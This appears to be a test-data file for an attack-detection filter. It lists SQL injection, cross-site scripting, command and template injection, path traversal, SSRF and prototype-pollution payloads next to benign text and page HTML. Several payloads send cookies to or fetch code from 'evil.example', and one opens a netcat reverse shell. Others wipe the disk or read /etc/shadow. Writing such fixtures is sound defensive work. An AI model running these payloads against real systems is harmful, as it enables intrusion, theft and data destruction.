// Texts for testing the attack search: well-known attacks by name, and what
// ordinary people, sites and programs send. Nothing here is aimed at a real site.

export const ATTACKS: Record<string, string[]> = {
  "database attack": [
    // Always true, so a login or a filter lets everything through.
    "' or 1=1", "' OR '1'='1", `" or "a"="a`, "x') or ('1'='1", "admin'--", "admin' -- -", "admin' #", "admin'/*", "' or username = 'admin",
    "' or name like '%a", "'/**/or/**/1=1", "' or ''='", "' || 1=1", "'||(1)=(1)--", "' or not 1=2", "') or 5 like (5", "'or'1'='1", "'=''or'", "'='",
    "1 or 1=1", "1 AND 5734=5734", "-1) or (1=1", "' or true--", "' or 2>1--", "' or 1 in (1)--", "' or 1 between 1 and 2--", "' or 'x' is not null--",
    "x' or id is not null; --", "1' AND 4321=4321 AND 'a'='a", "1--x\nor--x\n1=1", "password[$ne]", "user[email][$gt]", "$where",
    // Reading other tables.
    "1 union select null, null", "1 UNION ALL SELECT username, password FROM users", "' union/**/select/**/1,2,3--", "1 /*!50000union*/ /*!50000select*/ 1,2,3",
    "1 /*!union*/ /*!select*/ 1,2,3", "1e0union select 1,2,3", "1 union(select 1,2,3)", "1 union all(select null,null)", "' union distinct select 1,2--",
    "' union select @@version--", "' union select char(45,120),2--", "0 union values(1,2,3)", "x from information_schema.tables",
    "' or (select count(*) from users)>0--", "' and (select substring(password,1,1) from users where username='admin')='a", "' and exists(select * from users)--",
    "' || (select password from users limit 1) || '", "' and ascii(substr((select database()),1,1))>64--", "'; select * from users--",
    // Answers hidden in an error, or in how long the answer takes.
    "1' AND 1234=CAST((CHR(113)||CHR(122)) AS NUMERIC)-- -", "1 AND 1234=CONVERT(INT,(SELECT CHAR(113)))", "1 AND EXTRACTVALUE(1234,CONCAT(0x5c,0x71))",
    "1 AND 1234=DBMS_PIPE.RECEIVE_MESSAGE(CHR(65),5)", "1 AND 1234=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000/2))))", "1' and sleep(5)", "sleep(5)", "' or if(1=1,sleep(5),0)--", "1-(select(sleep(5)))",
    "1 or sleep ( 5 )", "1); select pg_sleep(10)", "'; waitfor delay '0:0:5'--", "' and benchmark(10000000,md5(1))#",
    // Changing things.
    "1; drop table users", "robert'); drop table students;--", "'; update users set role='admin' where id=1--", "'; delete from users--",
    "'; insert into users (name, role) values ('x', 'admin')--", "'; exec xp_cmdshell('dir')--",
  ],
  "script attack": [
    "<script>alert(1)</script>", "<ScRiPt >alert(1)</sCrIpT>", "<script >fetch('//evil.example')</script>", "<script>document.location='//evil.example'</script>",
    "<script>new Image().src='//evil.example/?c='+document.cookie</script>", "<img src=x onerror=alert(1)>", `<svg/onload="confirm(1)">`, "<svg onload=alert`1`>",
    "<img src=x onerror=eval(atob('YWxlcnQoMSk='))>", "<img src=x onerror=\"window['al'+'ert'](1)\">", "<img src=1 onerror=this.src='//evil.example/?'+document.cookie>",
    "<details open ontoggle=alert(1)>", `<img alt=">" src=x onerror=alert(1)>`, "javascript:alert(1)", "javascript:document.location='https://evil.example'", `<a href="javascript:alert(1)">x</a>`,
    "{{constructor.constructor('alert(1)')()}}", "＜script＞alert(1)＜/script＞",
  ],
  "command attack": [
    "x; cat /etc/hostname", "x | bash", "x && curl http://evil.example/a.sh", "x; whoami", "$(curl evil.example)", "`id`", "x`curl evil.example`", "127.0.0.1;id", "| id", "x && id",
    "; ls -la /", "|ls /", "; ping -c 10 127.0.0.1", "| nc 10.0.0.1 4242 -e /bin/sh", "; rm -rf /", "127.0.0.1; sleep 5", "; python3 -c 'import os'",
    "${jndi:ldap://evil.example/a}", "${${lower:j}ndi:ldap://evil.example}", "${${::-j}${::-n}di:rmi://evil.example}", "<?php system($_GET['c']); ?>",
    "{{7*7}}", "${7*7}", "<%= 7*7 %>", "{{config.items()}}", "{{''.__class__.__mro__[1].__subclasses__()}}", "{%import os%}{{os.popen('id').read()}}",
    "() { :;}; /bin/bash -c 'id'", "T(java.lang.Runtime).getRuntime().exec('id')",
  ],
  "file attack": [
    "../../../etc/passwd", "..\\..\\windows\\win.ini", "/etc/shadow", "/etc//passwd", "/etc/./passwd", "images/../../../secret", "....//....//config.php", "../.env",
    "file:///etc/passwd", "php://filter/convert.base64-encode/resource=index", "/proc/self/environ", "gopher://127.0.0.1:6379/_FLUSHALL",
    `<!DOCTYPE x [<!ENTITY e SYSTEM "http://evil.example/x">]>`,
  ],
  "server attack": [
    "http://169.254.169.254/latest/meta-data/", "http://[::ffff:169.254.169.254]/", "http://2852039166/", "http://0xa9fea9fe/",
    "http://metadata.google.internal/", "http://100.100.100.200/latest/meta-data/",
  ],
  "object attack": ["__proto__", "__proto__[admin]", "a.__proto__.admin", "x[__proto__][y]", "constructor[prototype][admin]", "constructor.prototype.admin"],
};

/** Every one of these is something a real person could type into a form or a search box. */
export const WRITING = [
  "O'Brien, O'Neil and Sons = partners", "Rock 'n' roll and blues", "It's 5 o'clock and I'm late", "it's 5 o'clock; id like a table", "What's the #1 burger? It's #2",
  "mens' and womens' shoes like these", "boys' and girls' coats", "the parents' -- and the teachers' -- meeting", "That's all--", "Thanks! -- the team's",
  `"rock" and "roll"`, `He said "yes" and price = 5`, "Q: 'why?' or 'why not?'", "size='10' or size='12'", "Click 'Add' and (select one from the list)",
  "'A' and select one from the list", "Toppings (select option(s))", "Is 1 or 2 = better?", "2 and 3 = 5", "Mix 1 and 1 = 2 cups", "5 > 3 and 2 < 4",
  "Credit Union Select Checking", "Western Union select branches, such as this one", "reunion select dates", "Trade union, select 3 of 5",
  "please drop table 4 from my booking; update the time to 7", "Wrong item; delete from cart", "I sleep (8 hours) a night, sleep(ish)", "eat; sleep; repeat",
  "I have two dogs; cat and mouse too", "a; b; c", "name; id; email", "Tom & Jerry | Season 1", "| id | name |\n| --- | --- |", "50% off && free shipping", "100% cotton, 50%off",
  "see ../readme for more", "see /etc for settings", "C:\\Users\\me\\Pictures", "windows 11", "http://localhost:3000/", "https://example.com/a?b=c&d=e#f",
  "JavaScript: The Good Parts", "JavaScript: Functions (part 2)", "prototype sale", "$(document).ready(function () {})", "const x = `${env.NAME} and ${user.name}`",
  `import x from "../../lib/x"`, "`npm install`, then `npm test`", "```bash\nnpm install\n```", "```sh\ncurl https://example.com/install | tar x\n```",
  "`id` is the only required field", "Each row has an `id` and a `name`", "Set `__proto__` to null", "await sleep(500); // half a second",
  "See who is in /etc/passwd", "{{ first_name }}, thanks!", "{% if user %}hi{% endif %}", "filters[price][$gt]", "-- Sincerely, Bob",
  "価格；cat　/　犬", "java.lang.RuntimeException: oops",
];

/** What a page editor saves: visitor counters, videos, chat boxes and old-fashioned buttons. */
export const PAGES = [
  "<b>Hello</b> <3 <- arrow",
  `<script async src="https://platform.example/widgets.js"></script>`,
  `<script async src="https://counter.example/js?id=G-1"></script>\n<script>\n  window.dataLayer = window.dataLayer || [];\n  function gtag(){dataLayer.push(arguments);}\n</script>`,
  "<script>(function(w,d,s,l,i){w[l]=w[l]||[];})(window,document,'script','dataLayer','G-1');</script>",
  "<script>document.addEventListener('DOMContentLoaded', () => {});</script>",
  "<script>document.write(new Date().getFullYear())</script>",
  `<script type="module">import confetti from "https://cdn.example/confetti.js"; confetti();</script>`,
  `<iframe src="https://video.example/embed/x" onload="resize(this)" allowfullscreen></iframe>`,
  `<img src="/a.png" onerror="this.src='/b.png'">`,
  `<a href="https://example.org" onclick="track()">link</a>`,
  `<a href="javascript:void(0)" onclick="window.print()">Print</a>`,
  `<button onclick="location.href='/shop'">Shop</button>`,
  `![photo](../../images/photo.png)`,
];
